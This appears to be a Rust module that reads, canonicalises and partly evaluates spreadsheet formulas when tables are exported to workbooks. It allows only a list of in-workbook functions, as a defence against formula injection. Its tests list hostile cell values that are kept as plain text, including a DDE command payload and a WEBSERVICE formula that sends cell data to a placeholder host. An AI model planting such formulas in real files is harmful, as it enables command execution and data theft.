//! The formulas of a table that becomes a workbook. A cell that begins with `=` is one when all of it can be read as one:
//! cells, numbers and words in quotes, reckoned with by functions that stay inside the workbook. What else begins so stays the
//! words it is, for a table may hold somebody else's, and a workbook's formula can fetch and open things. What a formula comes to
//! is kept beside it where it can be reckoned here: a program that only shows a file has nothing else to show, and neither has the
//! run that reads its work back. Excel and the others reckon it anew.

use std::{
    cell::{Cell, RefCell},
    collections::HashMap,
};

use super::{Table, column, is_number, letters};

/// The functions that are taken.
const FUNCTIONS: &[&str] = &[
    "ABS", "AND", "AVERAGE", "AVERAGEIF", "AVERAGEIFS", "CEILING", "CONCATENATE", "COUNT", "COUNTA", "COUNTBLANK", "COUNTIF", "COUNTIFS", "DATE", "DAY", "DAYS", "EDATE", "EOMONTH", "EXP", "FLOOR",
    "FV", "HLOOKUP", "HOUR", "IF", "IFERROR", "INDEX", "INT", "ISBLANK", "ISNUMBER", "LARGE", "LEFT", "LEN", "LN", "LOG", "LOWER", "MATCH", "MAX", "MEDIAN", "MID", "MIN", "MINUTE", "MOD", "MONTH",
    "NOT", "NOW", "NPV", "OR", "PI", "PMT", "POWER", "PRODUCT", "PROPER", "PV", "RANK", "RIGHT", "ROUND", "ROUNDDOWN", "ROUNDUP", "ROW", "ROWS", "SMALL", "SQRT", "STDEV", "SUBSTITUTE",
    "SUBTOTAL", "SUM", "SUMIF", "SUMIFS", "SUMPRODUCT", "TEXT", "TODAY", "TRIM", "UPPER", "VALUE", "VAR", "VLOOKUP", "WEEKDAY", "YEAR",
];
/// The signs between two parts, from those that bind least to those that bind most.
const SIGNS: [&[&str]; 5] = [&["<>", "<=", ">=", "=", "<", ">"], &["&"], &["+", "-"], &["*", "/"], &["^"]];
/// The most cells that are looked at to reckon a workbook, and how deep a formula may stand in another.
const LOOKS: usize = 3_000_000;
const DEEP: usize = 60;

/// A part of a formula.
enum Part {
    Number(f64),
    Words(String),
    Truth(bool),
    /// An argument that is left empty.
    Nothing,
    /// Cells from one corner to the other: the sheet, the first and last column, the first and last row.
    Cells(usize, [usize; 2], [usize; 2]),
    Call(String, Vec<Part>),
    Minus(Box<Part>),
    Percent(Box<Part>),
    Pair(Box<Part>, &'static str, Box<Part>),
}

/// What a part comes to.
#[derive(Clone, Debug, PartialEq)]
pub(super) enum Worth {
    Number(f64),
    Words(String),
    Truth(bool),
    Empty,
}

/// The formula in `cell`, as a workbook keeps it (without its `=`); none when it is not one.
pub(super) fn written(cell: &str, names: &[String]) -> Option<String> {
    read(cell, 0, names).map(|(_, written)| written)
}

/// Reads a cell of the sheet `here`: its parts, and the formula written the one way every program reads.
fn read(cell: &str, here: usize, names: &[String]) -> Option<(Part, String)> {
    let mut reader = Reader { rest: cell.strip_prefix('=')?, out: String::new(), here, names, deep: 0 };
    let part = reader.pair(0)?;
    reader.rest.trim().is_empty().then_some((part, reader.out))
}

struct Reader<'a> {
    rest: &'a str,
    out: String,
    here: usize,
    names: &'a [String],
    deep: usize,
}

impl<'a> Reader<'a> {
    /// Takes `sign` when it comes next.
    fn sign(&mut self, sign: &str) -> bool {
        self.rest = self.rest.trim_start();
        let Some(rest) = self.rest.strip_prefix(sign) else { return false };
        self.rest = rest;
        self.out.push_str(sign);
        true
    }

    /// Parts with signs between them that bind as `level` or more.
    fn pair(&mut self, level: usize) -> Option<Part> {
        let Some(signs) = SIGNS.get(level) else { return self.one() };
        let mut left = self.pair(level + 1)?;
        while let Some(sign) = signs.iter().find(|sign| self.sign(sign)) {
            left = Part::Pair(Box::new(left), sign, Box::new(self.pair(level + 1)?));
        }
        Some(left)
    }

    /// One part, with the signs before and behind it.
    fn one(&mut self) -> Option<Part> {
        self.deep += 1;
        if self.deep > DEEP {
            return None;
        }
        let mut part = if self.sign("-") {
            Part::Minus(Box::new(self.one()?))
        } else if self.sign("+") {
            self.one()?
        } else if self.sign("(") {
            let inner = self.pair(0)?;
            self.sign(")").then_some(inner)?
        } else {
            self.word()?
        };
        while self.sign("%") {
            part = Part::Percent(Box::new(part));
        }
        self.deep -= 1;
        Some(part)
    }

    /// A number, words in quotes, a function with its arguments, or cells.
    fn word(&mut self) -> Option<Part> {
        self.rest = self.rest.trim_start();
        if let Some(quoted) = self.rest.strip_prefix('"') {
            let (words, rest) = until(quoted, '"')?;
            self.out.push_str(&self.rest[..self.rest.len() - rest.len()]);
            self.rest = rest;
            return Some(Part::Words(words));
        }
        let end = self.rest.find(|sign: char| !sign.is_ascii_alphanumeric() && sign != '.').unwrap_or(self.rest.len());
        let word = &self.rest[..end];
        if word.starts_with(|sign: char| sign.is_ascii_digit() || sign == '.') && !self.rest[end..].starts_with([':', '!']) {
            let number = word.parse().ok()?;
            self.rest = &self.rest[end..];
            self.out.push_str(word);
            return Some(Part::Number(number));
        }
        let name = word.to_ascii_uppercase();
        if self.rest[end..].trim_start().starts_with('(') {
            let known = FUNCTIONS.contains(&name.as_str());
            self.rest = &self.rest[end..];
            self.out.push_str(&name);
            return (known && self.sign("(")).then(|| self.arguments())?.map(|arguments| Part::Call(name, arguments));
        }
        if matches!(name.as_str(), "TRUE" | "FALSE") {
            self.rest = &self.rest[end..];
            self.out.push_str(&name);
            return Some(Part::Truth(name == "TRUE"));
        }
        self.cells()
    }

    fn arguments(&mut self) -> Option<Vec<Part>> {
        let mut arguments = Vec::new();
        if self.sign(")") {
            return Some(arguments);
        }
        loop {
            self.rest = self.rest.trim_start();
            arguments.push(if self.rest.starts_with([',', ';', ')']) { Part::Nothing } else { self.pair(0)? });
            if self.sign(")") {
                return Some(arguments);
            }
            // Where a comma stands in a number, a semicolon stands between arguments; a file has the comma.
            self.rest = self.rest.trim_start().strip_prefix([',', ';'])?;
            self.out.push(',');
        }
    }

    /// `B2`, `$B$2:C9`, `B:B`, `2:4`, and any of these in another sheet of the workbook.
    fn cells(&mut self) -> Option<Part> {
        let mut sheet = self.here;
        if let Some((name, rest)) = self.sheet() {
            sheet = self.names.iter().position(|known| crate::work::names::same(known, &name))?;
            self.out.push_str(&format!("'{}'!", self.names[sheet].replace('\'', "''")));
            self.rest = rest;
        }
        let first = self.corner()?;
        let last = if self.sign(":") { self.corner()? } else if first.0.is_some() && first.1.is_some() { first } else { return None };
        let span = |from: Option<usize>, to: Option<usize>, most: usize| match (from, to) {
            (Some(from), Some(to)) => Some([from.min(to), from.max(to)]),
            (None, None) => Some([0, most - 1]),
            _ => None,
        };
        Some(Part::Cells(sheet, span(first.0, last.0, 16_384)?, span(first.1, last.1, 1_048_576)?))
    }

    /// The name of a sheet before a `!`.
    fn sheet(&self) -> Option<(String, &'a str)> {
        let rest = self.rest.trim_start();
        let (name, rest) = match rest.strip_prefix('\'') {
            Some(quoted) => until(quoted, '\'')?,
            None => {
                let end = rest.find(|sign: char| !sign.is_alphanumeric() && sign != '_')?;
                (rest[..end].to_string(), &rest[end..])
            }
        };
        Some((name, rest.strip_prefix('!')?))
    }

    /// The column and the row of a cell, or one of them.
    fn corner(&mut self) -> Option<(Option<usize>, Option<usize>)> {
        let rest = self.rest.trim_start();
        let after = rest.strip_prefix('$').unwrap_or(rest);
        let word = &after[..after.find(|sign: char| !sign.is_ascii_alphabetic()).unwrap_or(after.len())];
        let at = match word {
            "" => None,
            word => Some(column(word).filter(|at| *at < 16_384)?),
        };
        let (held, rest) = if word.is_empty() { (false, rest) } else { (rest.starts_with('$'), &after[word.len()..]) };
        let after = rest.strip_prefix('$').unwrap_or(rest);
        let digits = &after[..after.find(|sign: char| !sign.is_ascii_digit()).unwrap_or(after.len())];
        let row = match digits {
            "" => None,
            digits => Some(digits.parse::<usize>().ok().filter(|row| (1..=1_048_576).contains(row))? - 1),
        };
        let (fixed, rest) = if digits.is_empty() { (false, rest) } else { (rest.starts_with('$'), &after[digits.len()..]) };
        // A name of the person's own, or a word: no cell.
        if (at.is_none() && row.is_none()) || rest.starts_with(|sign: char| sign.is_alphanumeric() || matches!(sign, '_' | '.' | '$' | '!' | '[' | '(')) {
            return None;
        }
        let mark = |held: bool| if held { "$" } else { "" };
        if let Some(at) = at {
            self.out.push_str(&format!("{}{}", mark(held), letters(at)));
        }
        if let Some(row) = row {
            self.out.push_str(&format!("{}{}", mark(fixed), row + 1));
        }
        self.rest = rest;
        Some((at, row))
    }
}

/// The words up to `quote`, which is written twice inside them, and what comes behind it.
fn until(quoted: &str, quote: char) -> Option<(String, &str)> {
    let mut words = String::new();
    let mut signs = quoted.char_indices().peekable();
    while let Some((at, sign)) = signs.next() {
        if sign != quote {
            words.push(sign);
        } else if signs.peek().is_some_and(|(_, next)| *next == quote) {
            signs.next();
            words.push(quote);
        } else {
            return Some((words, &quoted[at + quote.len_utf8()..]));
        }
    }
    None
}

/// What the cells of a workbook's tables come to, each formula reckoned once.
pub(super) struct Reckoner<'a> {
    tables: &'a [Table],
    names: &'a [String],
    known: RefCell<HashMap<[usize; 3], Option<Worth>>>,
    looks: Cell<usize>,
    deep: Cell<usize>,
}

impl<'a> Reckoner<'a> {
    pub(super) fn new(tables: &'a [Table], names: &'a [String]) -> Self {
        Self { tables, names, known: RefCell::default(), looks: Cell::new(0), deep: Cell::new(0) }
    }

    /// What a cell holds, or what its formula comes to; none when that cannot be reckoned here.
    pub(super) fn cell(&self, sheet: usize, row: usize, column: usize) -> Option<Worth> {
        self.looks.set(self.looks.get() + 1);
        if self.looks.get() > LOOKS || self.deep.get() > DEEP {
            return None;
        }
        let text = self.tables.get(sheet)?.rows.get(row).and_then(|row| row.get(column)).map_or("", String::as_str);
        if text.is_empty() {
            return Some(Worth::Empty);
        }
        if is_number(text) {
            return text.parse().ok().map(Worth::Number);
        }
        let place = [sheet, row, column];
        if let Some(known) = self.known.borrow().get(&place) {
            return known.clone();
        }
        let Some((part, _)) = read(text, sheet, self.names) else { return Some(Worth::Words(text.to_owned())) };
        // In a ring of formulas each waits for the next one: while a cell is being reckoned it comes to nothing.
        self.known.borrow_mut().insert(place, None);
        self.deep.set(self.deep.get() + 1);
        let worth = self.part(&part);
        self.deep.set(self.deep.get() - 1);
        self.known.borrow_mut().insert(place, worth.clone());
        worth
    }

    fn part(&self, part: &Part) -> Option<Worth> {
        let worth = match part {
            Part::Number(number) => Worth::Number(*number),
            Part::Words(words) => Worth::Words(words.clone()),
            Part::Truth(truth) => Worth::Truth(*truth),
            Part::Nothing => Worth::Empty,
            Part::Cells(sheet, [left, right], [top, bottom]) => {
                if left != right || top != bottom {
                    return None;
                }
                self.cell(*sheet, *top, *left)?
            }
            Part::Call(name, arguments) => self.call(name, arguments)?,
            Part::Minus(inner) => Worth::Number(-number(&self.part(inner)?)?),
            Part::Percent(inner) => Worth::Number(number(&self.part(inner)?)? / 100.),
            Part::Pair(left, sign, right) => paired(&self.part(left)?, sign, &self.part(right)?)?,
        };
        match worth {
            Worth::Number(number) if !number.is_finite() => None,
            worth => Some(worth),
        }
    }

    fn call(&self, name: &str, arguments: &[Part]) -> Option<Worth> {
        let one = |at: usize| arguments.get(at).map(|part| self.part(part));
        Some(match name {
            "SUM" => Worth::Number(self.numbers(arguments)?.iter().sum()),
            "PRODUCT" => Worth::Number(self.numbers(arguments)?.iter().product()),
            "COUNT" => Worth::Number(self.numbers(arguments)?.len() as f64),
            "MIN" => Worth::Number(self.numbers(arguments)?.into_iter().reduce(f64::min).unwrap_or(0.)),
            "MAX" => Worth::Number(self.numbers(arguments)?.into_iter().reduce(f64::max).unwrap_or(0.)),
            "AVERAGE" => {
                let numbers = self.numbers(arguments)?;
                Worth::Number(numbers.iter().sum::<f64>() / numbers.len() as f64)
            }
            "ABS" => Worth::Number(number(&one(0)??)?.abs()),
            "ROUND" => {
                let by = 10f64.powi(number(&one(1)??)? as i32);
                Worth::Number(short(number(&one(0)??)? * by).round() / by)
            }
            "IF" => match (one(0)??, one(1), one(2)) {
                (Worth::Truth(true), Some(then), _) => then?,
                (Worth::Truth(false), Some(_), Some(other)) => other?,
                _ => return None,
            },
            _ => return None,
        })
    }

    /// The numbers among the arguments: of cells those that are numbers, of what else there is each one.
    fn numbers(&self, arguments: &[Part]) -> Option<Vec<f64>> {
        let mut numbers = Vec::new();
        for argument in arguments {
            let Part::Cells(sheet, [left, right], [top, bottom]) = argument else {
                numbers.push(number(&self.part(argument)?)?);
                continue;
            };
            let rows = &self.tables.get(*sheet)?.rows;
            for (row, cells) in rows.iter().enumerate().take(bottom.saturating_add(1)).skip(*top) {
                for column in *left..cells.len().min(right + 1) {
                    if let Worth::Number(number) = self.cell(*sheet, row, column)? {
                        numbers.push(number);
                    }
                }
            }
        }
        Some(numbers)
    }
}

fn number(worth: &Worth) -> Option<f64> {
    match worth {
        Worth::Number(number) => Some(*number),
        Worth::Empty => Some(0.),
        Worth::Truth(truth) => Some(f64::from(u8::from(*truth))),
        // Words that look like a number are none to Excel's sums either, and what it does with them elsewhere is its own.
        Worth::Words(_) => None,
    }
}

fn paired(left: &Worth, sign: &str, right: &Worth) -> Option<Worth> {
    use std::cmp::Ordering::{Equal, Greater, Less};
    if sign == "&" {
        return Some(Worth::Words(shown(left) + &shown(right)));
    }
    if matches!(sign, "+" | "-" | "*" | "/" | "^") {
        let (left, right) = (number(left)?, number(right)?);
        return Some(Worth::Number(match sign {
            "+" => left + right,
            "-" => left - right,
            "*" => left * right,
            "/" => left / right,
            _ => left.powf(right),
        }));
    }
    let order = match (left, right) {
        (Worth::Words(left), Worth::Words(right)) => left.to_lowercase().cmp(&right.to_lowercase()),
        (Worth::Words(_), _) | (_, Worth::Words(_)) => return None,
        _ => short(number(left)?).partial_cmp(&short(number(right)?))?,
    };
    Some(Worth::Truth(match sign {
        "=" => order == Equal,
        "<>" => order != Equal,
        "<" => order == Less,
        ">" => order == Greater,
        "<=" => order != Greater,
        _ => order != Less,
    }))
}

/// A number without the noise of how it is kept: a sheet shows fifteen digits at most.
fn short(number: f64) -> f64 {
    format!("{number:.14e}").parse().unwrap_or(number)
}

/// What a cell comes to, as a workbook keeps it.
pub(super) fn shown(worth: &Worth) -> String {
    match worth {
        Worth::Number(number) => format!("{}", short(*number)),
        Worth::Words(words) => words.clone(),
        Worth::Truth(truth) => if *truth { "TRUE" } else { "FALSE" }.into(),
        Worth::Empty => String::new(),
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn tables() -> Vec<Table> {
        let rows = |rows: &[&[&str]]| rows.iter().map(|row| row.iter().map(|cell| cell.to_string()).collect()).collect();
        vec![
            Table { name: "Costs".into(), rows: rows(&[&["Item", "Price", "Count", "Sum"], &["Tea", "0.1", "3", "=B2*C2"], &["Cake", "2.50", "4", "=B3*C3"], &["Total", "", "=SUM(C2:C3)", "=sum(D2:D3)"]]) },
            Table { name: "My plan".into(), rows: rows(&[&["=Costs!D4*(1+10%)", "=A3", "=\"All: \"&Costs!C4"], &["=IF(Costs!D4>10,\"dear\",\"cheap\")", "=ROUND(1.005;2)", "=B1+1"], &["=B1", "x", "=AVERAGE(Costs!B:B)"]]) },
        ]
    }

    #[test]
    fn a_formula_is_written_one_way_and_reckoned_where_it_can_be() {
        let (tables, names) = (tables(), vec!["Costs".to_string(), "My plan".to_string()]);
        let reckoner = Reckoner::new(&tables, &names);
        let is = |sheet, row, column| reckoner.cell(sheet, row, column).map(|worth| shown(&worth));
        assert_eq!([is(0, 1, 3), is(0, 3, 2), is(0, 3, 3)], ["0.3", "7", "10.3"].map(|text| Some(text.to_string())));
        assert_eq!([is(1, 0, 0), is(1, 0, 2), is(1, 1, 0), is(1, 1, 1), is(1, 2, 2)], ["11.33", "All: 7", "dear", "1.01", "1.3"].map(|text| Some(text.to_string())));
        assert_eq!([is(1, 0, 1), is(1, 2, 0), is(1, 1, 2)], [None, None, None], "two formulas that wait for each other come to nothing");
        assert_eq!(written("= sum( b2 : $b$6 ) / 2", &names).unwrap(), "SUM(B2:$B$6)/2");
        assert_eq!(written("=SUMIF(costs!A:A;\"Tea\"; 'My plan'!B1)", &names).unwrap(), "SUMIF('Costs'!A:A,\"Tea\",'My plan'!B1)");
        assert_eq!(written("=-B2^2%<>TRUE", &names).unwrap(), "-B2^2%<>TRUE");
    }

    /// What would be refused by Excel spoils the whole file, and what goes out of the workbook is not for a table to do.
    #[test]
    fn what_is_no_formula_or_leaves_the_workbook_stays_words() {
        for cell in [
            "=", "= hello", "=SUM(B2:B6", "=SUM(B2,,)+", "=B2 B3", "=1+", "=--", "=B0", "=ABCD1", "=Total", "=\"open", "=Other!B2", "SUM(B2)", "=SUM", "=B2:",
            "=HYPERLINK(\"https://a.example\",\"see\")", "=WEBSERVICE(\"https://a.example/?\"&B2)", "=cmd|' /C calc'!A0", "=[other.xlsx]Costs!A1", "='https://a.example/[b.xlsx]Costs'!A1", "=INDIRECT(\"A1\")",
        ] {
            assert_eq!(written(cell, &["Costs".into()]), None, "{cell}");
        }
        assert!(written(&format!("={}1{}", "(".repeat(5_000), ")".repeat(5_000)), &[]).is_none(), "too deep to be meant");
    }
}
